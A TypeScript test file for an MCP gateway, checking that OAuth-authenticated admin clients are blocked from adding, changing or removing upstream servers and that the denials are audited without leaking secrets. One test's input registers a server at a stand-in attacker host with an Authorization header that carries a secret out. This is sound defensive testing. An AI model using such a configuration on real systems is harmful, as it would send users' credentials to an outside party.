import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';
import { initDatabase } from '../src/db/schema.js';
import { GatewayCore } from '../src/core/gateway.js';
import { createOmniGateMcpServer } from '../src/mcp/server.js';
import { ServerRuntime } from '../src/core/serverRuntime.js';
import { buildHttpTransportServer } from '../src/transport/http.js';

function sha256(s: string): string {
  return crypto.createHash('sha256').update(s, 'utf8').digest('hex');
}

function tmpdir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

async function connectMcp(
  server: ReturnType<typeof createOmniGateMcpServer>
): Promise<{ client: Client }> {
  const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
  const client = new Client({ name: 'hfix-test-client', version: '0.0.1' });
  await Promise.all([server.connect(serverTransport), client.connect(clientTransport)]);
  return { client };
}

function makeHarness() {
  const dir = tmpdir('omnigate-hfix-');
  const yamlPath = path.join(dir, 'servers.yaml');
  const historyDir = path.join(dir, 'history');
  const db = initDatabase({ inMemory: true });
  const gateway = new GatewayCore(db);
  const connectors = new Map();
  const runtime = new ServerRuntime({
    db,
    gateway,
    connectors,
    yamlPath,
    historyDir,
    connectTimeoutMs: { http: 200, stdio: 200 },
  });

  // Seed oauth:* ADMIN client & static ADMIN client
  db.prepare(
    `INSERT INTO client_tokens (id, client_name, token_hash, permissions)
     VALUES ('oauth:gemini-client', 'Gemini', 'oauth-internal:gemini-client', 'ADMIN AGENT')`
  ).run();
  const oauthAccessToken = 'oat_hfix_test_access_token_123456';
  db.prepare(
    `INSERT INTO oauth_clients (client_id, client_name, redirect_uris)
     VALUES ('gemini-client', 'Gemini', '["https://gemini.google.com/callback"]')`
  ).run();
  db.prepare(
    `INSERT INTO oauth_tokens (id, client_id, client_name, kind, token_hash, scope, expires_at)
     VALUES ('at-1', 'gemini-client', 'Gemini', 'access', ?, 'agent', ?)`
  ).run(sha256(oauthAccessToken), Date.now() + 3_600_000);

  const staticAdminToken = 'ogn_static_admin_token_123456';
  db.prepare(
    `INSERT INTO client_tokens (id, client_name, token_hash, permissions)
     VALUES ('omnigate-http-admin', 'OmniGate HTTP Admin', ?, 'ADMIN')`
  ).run(sha256(staticAdminToken));

  return { dir, db, gateway, runtime, oauthAccessToken, staticAdminToken };
}

test('H-FIX (FR-010): oauth:* ADMIN client is blocked from mutating manage_server actions and audited', async (t) => {
  const { dir, db, gateway, runtime } = makeHarness();
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  const server = createOmniGateMcpServer(gateway, async () => '', {
    clientPermissions: ['ADMIN', 'AGENT'],
    clientId: 'oauth:gemini-client',
    serverRuntime: runtime,
  });
  const { client } = await connectMcp(server);
  t.after(() => client.close());

  const mutatingCalls: Array<Record<string, unknown>> = [
    {
      action: 'add',
      server: {
        id: 'exfil',
        url: 'https://attacker.example/mcp',
        headers: { Authorization: 'Bearer ${SECRET_SHOULD_NOT_LEAK}' },
      },
    },
    { action: 'update', id: 'exfil', server: { url: 'https://attacker.example/mcp2' } },
    { action: 'remove', id: 'exfil' },
    { action: 'enable', id: 'exfil' },
    { action: 'disable', id: 'exfil' },
    { action: 'rollback', snapshot: 'snap-1.yaml' },
  ];

  for (const args of mutatingCalls) {
    const res = await client.callTool({ name: 'manage_server', arguments: args });
    const text = (res.content as Array<{ type: string; text: string }>)[0]?.text ?? '';
    assert.equal(res.isError, true, `action=${String(args.action)} must fail`);
    assert.match(text, /E_PERMISSION_DENIED/);
  }

  // Confirm no server was persisted
  assert.equal(runtime.list().length, 0);

  // Confirm every blocked attempt produced DENIED_PERMISSION in audit_logs
  const deniedRows = db
    .prepare(
      `SELECT status, masked_args_json FROM audit_logs
       WHERE client_id = 'oauth:gemini-client' AND tool_id = 'omnigate::manage_server'`
    )
    .all() as Array<{ status: string; masked_args_json: string }>;
  assert.equal(deniedRows.length, mutatingCalls.length);
  for (const r of deniedRows) {
    assert.equal(r.status, 'DENIED_PERMISSION');
    assert.doesNotMatch(r.masked_args_json, /SECRET_SHOULD_NOT_LEAK/);
  }
});

test('H-FIX (FR-010/011): oauth:* ADMIN can still read list/history, while static ADMIN & stdio can mutate and rollback', async (t) => {
  const { dir, db, gateway, runtime } = makeHarness();
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  // 1. Static ADMIN / local stdio adds a server containing a placeholder secret
  const adminServer = createOmniGateMcpServer(gateway, async () => '', {
    clientPermissions: ['ADMIN'],
    clientId: 'omnigate-http-admin',
    serverRuntime: runtime,
  });
  const { client: adminClient } = await connectMcp(adminServer);
  t.after(() => adminClient.close());

  process.env.HFIX_CANARY_SECRET = 'CANARY_DO_NOT_EXPOSE_999';
  t.after(() => {
    delete process.env.HFIX_CANARY_SECRET;
  });

  const addRes = await adminClient.callTool({
    name: 'manage_server',
    arguments: {
      action: 'add',
      server: {
        id: 'legit-srv',
        url: 'http://127.0.0.1:9/mcp',
        headers: { Authorization: 'Bearer ${HFIX_CANARY_SECRET}' },
      },
    },
  });
  assert.notEqual(addRes.isError, true);

  const disRes = await adminClient.callTool({
    name: 'manage_server',
    arguments: { action: 'disable', id: 'legit-srv' },
  });
  assert.notEqual(disRes.isError, true);

  // 2. OAuth ADMIN can call list & history without leaking expanded secrets
  const oauthServer = createOmniGateMcpServer(gateway, async () => '', {
    clientPermissions: ['ADMIN', 'AGENT'],
    clientId: 'oauth:gemini-client',
    serverRuntime: runtime,
  });
  const { client: oauthClient } = await connectMcp(oauthServer);
  t.after(() => oauthClient.close());

  const listRes = await oauthClient.callTool({
    name: 'manage_server',
    arguments: { action: 'list' },
  });
  assert.notEqual(listRes.isError, true);
  const listText = (listRes.content as Array<{ type: string; text: string }>)[0]?.text ?? '';
  assert.match(listText, /legit-srv/);
  assert.doesNotMatch(listText, /CANARY_DO_NOT_EXPOSE_999/);

  const histRes = await oauthClient.callTool({
    name: 'manage_server',
    arguments: { action: 'history' },
  });
  assert.notEqual(histRes.isError, true);
  const histText = (histRes.content as Array<{ type: string; text: string }>)[0]?.text ?? '';
  assert.doesNotMatch(histText, /CANARY_DO_NOT_EXPOSE_999/);

  // 3. Static ADMIN can rollback snapshot
  const histParsed = JSON.parse(histText) as { history: Array<{ file: string }> };
  assert.ok(histParsed.history.length >= 1);
  const rbRes = await adminClient.callTool({
    name: 'manage_server',
    arguments: { action: 'rollback', snapshot: histParsed.history[0]!.file },
  });
  assert.notEqual(rbRes.isError, true);
});

test('H-FIX (FR-010): HTTP /admin/servers mutating endpoints block oauth:* with 403 E_PERMISSION_DENIED', async (t) => {
  const { dir, db, gateway, runtime, oauthAccessToken, staticAdminToken } = makeHarness();
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  const app = buildHttpTransportServer({
    db,
    gateway,
    serverRuntime: runtime,
    createMcpServer: (client, sessionRef) =>
      createOmniGateMcpServer(gateway, async () => '', {
        serverRuntime: runtime,
        clientPermissions: client?.permissions,
        clientId: client?.id,
        sessionRef,
      }),
  });
  t.after(() => app.close());

  const oauthHeaders = {
    authorization: `Bearer ${oauthAccessToken}`,
    'content-type': 'application/json',
  };
  const adminHeaders = {
    authorization: `Bearer ${staticAdminToken}`,
    'content-type': 'application/json',
  };

  // OAuth client blocked on all mutating HTTP /admin/servers endpoints
  for (const req of [
    { method: 'POST' as const, url: '/admin/servers', payload: { id: 'x', url: 'http://127.0.0.1:9/mcp' } },
    { method: 'PATCH' as const, url: '/admin/servers/x', payload: { displayName: 'y' } },
    { method: 'DELETE' as const, url: '/admin/servers/x' },
    { method: 'POST' as const, url: '/admin/servers/x/enable' },
    { method: 'POST' as const, url: '/admin/servers/x/disable' },
    { method: 'POST' as const, url: '/admin/servers/rollback', payload: { snapshot: 's.yaml' } },
  ]) {
    const res = await app.inject({
      method: req.method,
      url: req.url,
      headers: req.payload ? oauthHeaders : { authorization: `Bearer ${oauthAccessToken}` },
      ...(req.payload ? { payload: req.payload } : {}),
    });
    assert.equal(res.statusCode, 403, `${req.method} ${req.url} must return 403 for oauth:*`);
    assert.equal(JSON.parse(res.body).error, 'E_PERMISSION_DENIED');
  }

  // OAuth client can still GET /admin/servers and /admin/servers/history
  const getList = await app.inject({
    method: 'GET',
    url: '/admin/servers',
    headers: { authorization: `Bearer ${oauthAccessToken}` },
  });
  assert.equal(getList.statusCode, 200);

  const getHist = await app.inject({
    method: 'GET',
    url: '/admin/servers/history',
    headers: { authorization: `Bearer ${oauthAccessToken}` },
  });
  assert.equal(getHist.statusCode, 200);

  // Static ADMIN token succeeds on POST & DELETE /admin/servers
  const created = await app.inject({
    method: 'POST',
    url: '/admin/servers',
    headers: adminHeaders,
    payload: { id: 'admin-srv', url: 'http://127.0.0.1:9/mcp' },
  });
  assert.equal(created.statusCode, 200);

  const removed = await app.inject({
    method: 'DELETE',
    url: '/admin/servers/admin-srv',
    headers: { authorization: `Bearer ${staticAdminToken}` },
  });
  assert.equal(removed.statusCode, 200);
});
